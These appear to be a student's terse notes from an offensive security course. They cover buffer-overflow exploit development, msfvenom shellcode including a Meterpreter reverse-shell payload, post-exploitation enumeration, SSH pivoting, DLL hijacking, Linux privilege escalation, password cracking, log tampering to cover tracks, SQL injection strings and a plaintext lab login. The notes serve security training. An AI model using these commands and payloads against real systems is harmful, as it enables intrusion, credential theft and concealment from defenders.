# Day 1  
## morning  
### CTFs  
> Stack number 14  
> User: PAMU-007-M  
> Pass: Eta0RPadogUVAK1  
> PIVOT: 10.50.34.25  
## afternoon  
### Patching  
> Just do it  
# Day 2  
## morning  
### Exploit Development  
> Heap allocates to the stack, registers  
> Registers store arguments and elements  
> Base pointer (base), stack pointer(next in stack), instruction pointer(next intruction)  
> Want to overwrite all of the stack, take control of function/program  
> Want your shell code to execute  
> Non-executable stack, canaries, Address Space Layout Randomization, Data Execution Prevention  
> canaries are generated at runtime, leak the canary, put it back in, keep going  
> gdb = pdisass (name of function), red = vulnerable, infofunctions  
> wiremask.eu (buffer overflow generator)  
> to INPUT your scripts OUTPUT, run <<<$(python3 linuxbuff.py)  
> find a jump to somewhere, overwrite up to there, jump to something that you overwrote, shellcode should reside there  
### Stack Canaries  
> read the data in the stack canary, we can send it back to the program later because the canary stays the same throughout execution  
> first byte of the stack canary a NULL, meaning that string functions will stop when they hit it  
> partially overwrite and then put the NULL back or find a way to leak bytes at an arbitrary stack offset  
> format string vulnerabilities, can leak canary  
### Linux Shellcode  
> env - gdb func, show env, unset env COLUMNS/LINES, info proc map, find /b (start of heap), (beginning of stack), 0xff, 0xe4  
> if you use peda, run it, info proc map, jmpcall esp (memory address at beginning of heap)  
> msfvenom -p linux/x86/exec CMD="whoami && ifconfig" -b '\x00\xff\x0A\x0D' -f python  
> copy the shellcode, create the nop sled, ./func <<<$(python3 linuxbuff.py)  
> msfconsole, use payload/linux/x86/exec, show options, set CMD "whoami && ifconfig", generate -b '\x00\xff\x0A\x0D' -f python  
### Windows Shellcode  
> using Immunity debugger, must attach to the process  
> find the vulnerable server/port, nc banner grab it, create your socket script, find the offset with wiremask.edu, guess and check first  
> !mona modules, find the vulnerable dll, !mona jmp -r esp -m "essfunc.dll", copy the address  
> msfvenom -p windows/meterpreter/reverse_tcp lhost=(opstation) lport=4444 -b '\x00\xff\x0A\x0D' -f python  
> msfconsole, use multi/handler, show options, set payload windows/meterpreter/reverse_tcp, set lhost 0.0.0.0, run  
> make sure the NOP sled is right before the shellcode  
## afternoon  
# Day 3  
## morning  
### Post Exploitation  
> Enumerate the hosts, net user | cat/etc/passwd  
> Enumerate the process, tasklist /v | ps -elf  
> Enumerate the services, tasklist /svc | chkconfig or systemctl --type=service  
> Enumerate the network, ipconfig /all | ifconfig -a or ip a  
### Linux  
> whoami and hostname  
> ip a, ip neigh  
> ps -elf  
> rsyslog, security apps, scripts  
> uname -a  
> w  
> ss -nltp  
> pstree, htop  
> sudo -L  
> /etc/passwd and /etc/shadow  
### Windows  
> whoami, hostname  
> ipconfig /all  
> netstat /anop  
> net user, localgroup  
> tasklist  
> look through Users and System32  
> services.msc  
> C:\Windows\System32\drivers\etc\hosts  
> Look through Registry  
### Control Sockets  
```
> place the sockets in .ssh  
> mkdir cm  
#create first master socket to grayhost  
> ssh -M -S ~/.ssh/cm/gray -o "ControlPersist=10m" student@<IP>  
# access the socket  
> ssh -o "ControlPath=~/.ssh/cm/gray" gray  
# use it to navigate through the targets, using original master socket  
> ssh -O forward -L 11001:192.168.28.100:2222 -S ~/.ssh/cm/gray T1  
> ssh -p 11001 comrade@0.0.0.0  
> ssh -O forward -L 11002:192.168.28.120:4242 -S ~/.ssh/cm/gray T1  
> ssh -p 11002 comrade@0.0.0.0  
> ssh -O forward -L 11003:192.168.28.111:2222 -S ~/.ssh/cm/gray T1  
> ssh -p 11003 comrade@0.0.0.0  
# create a second master socket, through one of the first ones  
> ssh -M -S ~/.ssh/cm/T2 -o "ControlPersist=10m" -p 11003 comrade@0.0.0.0  
> ssh -o "ControlPath=~/.ssh/cm/T2" T2  
# scp through that master socket  
> scp -o "ControlPath=~/.ssh/cm/T2" a:/tmp/nuclearlaunchcodes.txt /home/student/sockets.txt  
> to close, just change your sockets from forward to cancel  
> in /home/student/.ssh, vim config  
Host gray
Hostname IP
User student
ControlPath ~/.ssh/cm/gray
ControlMaster auto
Password 
```
## afternoon  
# Day 4  
## morning  
### Windows
> Kernel mode vs User mode  
> Privileged vs Unprivileged  
> Access Tokens, SIDs, DACLs, SACLs  
> DLL Search Order = KnownDLLs, run directory, GetSystemDirectory(), GetWindowDirectory(), current directory  
> Integrity Levels = Untrusted, Low, Medium, High, System  
> UAC = notifications about programs/services making changes to the computer  
> Executable run levels = asInvoker, highestAvailable  
> Scheduled Tasks/Services = System Level, vulnerable executables, permissions  
> Task Scheduler = look at general, trigger, action, author, creation time  
> check properties of anything started, find vulnerabilities, find the dlls, replace them  
> using procmon, apply filters to find exactly what you need  
> look for name not founds  
> use msfvenom to build a dll to inject and hijack with  
> upload the dll to the windows machine, place it where it needs to go, run  
> scp student@10.50.27.45:/home/student/SEC/Windows/SSPICLI.dll C:\Users\Student\Desktop  
> find the services, go through services with no description, go through properties  
> if you can write to the directory you can replace the binary to do whatever you want  
> use msfvenom again, create an executable and upload it  
> check the start mechanisms for services  
> check the registry, look through run and runonce  
> HKLM vs HKCU  
> auditpol /get /category:*  
> eventvwr  
> Application, Security, System Logs  
> look through event ids  
> be wary of logs  
## afternoon  
# Day 5  
## morning  
### Linux  
### Privilege Escalation = do things that regular users cannot  
> Lateral Escalation  
> hostname and whoami  
> sudo -l  
> gtfobins  
> crontabs, nonstandard programs  
> buffer overflow  
> SUID/GUID permissions  
> watch out for nonstandard programs, scripts  
> /tmp, /etc/shadow  
> $PATH  
> crontab guru  
> /var/spool/cron/crontabs  
> gdb + sudo -l  
### Persistence  
> continuous access, good to do first  
> look for listeners, cronjobs, weird scripts  
> initial access, persistence, escalation, new persistence, remove old  
> adding vs hijacking an account  
> Bootprocess persistence  
> Outdated Kernel Modules/versions  
### Covering Tracks  
> Plan your steps, know the system, logging, obfuscate  
> Artifacts  
> system usage, processor, graphics cards  
> unset HISTFILE  
> /var/log  
> rsyslog, syslog  
> auth.log, btmp, utmp, wtmp  
> cat log | egrep -v IP > newlog  
> strings, head, tail, less  
> inodes, should keep them the same  
> cat log | egrep -v IP > newlog  
> touch -l  
> touch -r  
> check the remote logging config  
> /etc/rsyslog.conf vs /etc/rsyslog.d/*  
> grep "IncludeConfig" /etc/rsyslog.conf  
> <facility>.<pririty>, where it is saved at  
> @@ or @, port 514 indicates the remote logging  
```
             Numerical      Facility
             Code
              0             kernel messages
              1             user-level messages
              2             mail system
              3             system daemons
              4             security/authorization messages
              5             messages generated internally by syslogd
              6             line printer subsystem
              7             network news subsystem
              8             UUCP subsystem
              9             clock daemon
             10             security/authorization messages
             11             FTP daemon
             12             NTP subsystem
             13             log audit
             14             log alert
             15             clock daemon (note 2)
             16             local use 0  (local0)
             17             local use 1  (local1)
             18             local use 2  (local2)
             19             local use 3  (local3)
             20             local use 4  (local4)
             21             local use 5  (local5)
             22             local use 6  (local6)
             23             local use 7  (local7)
```
```
get initial access, hostname, whoami, ip a  
cat /etc/passwd, look for root/zeus  
sudo -l, find the command you can execute  
copy and paste
sudo apt-get changelog apt
!/bin/bash
find / -type f -perm /4000 -ls 2>/dev/null
find / -type f -perm /2000 -ls 2>/dev/null
find / -type f -perm /6000 -ls 2>/dev/null
read any nonstandard programs
ls /etc/rsyslog.d/
cat /etc/rsyslog.conf
check the config files  
/var/log, read the syslog  
sudo apt install john
create a passwd list, need to sudo cat /etc/passwd
john passwords.txt --wordlist=/home/student/YourList.txt
john passwords.txt, uses rockyou.txt
john --show passwords.txt
PATH=.:$PATH
create a script that does something
```
## afternoon  
# Day 6  
## morning  
### SQL Injection  
> make sure to read any html available  
> single quote will return extra info in fields  
> first you need to discover the fields, find normal usage, input/output  
> second you should test for a vulnerability using ' or 1='1  
> third you find the columns UNION SELECT 1,2,3  
> fourth is the golden rule, UNION SELECT 1,2,3 FROM information_schema.tables/columns  
> fifth, find custom databases  
> sixth UNION SELECT table_schema, table_name, column_name FROM information_schema.columns; #  
> the three selected are the column_name, information is the schema, columns is the table_name  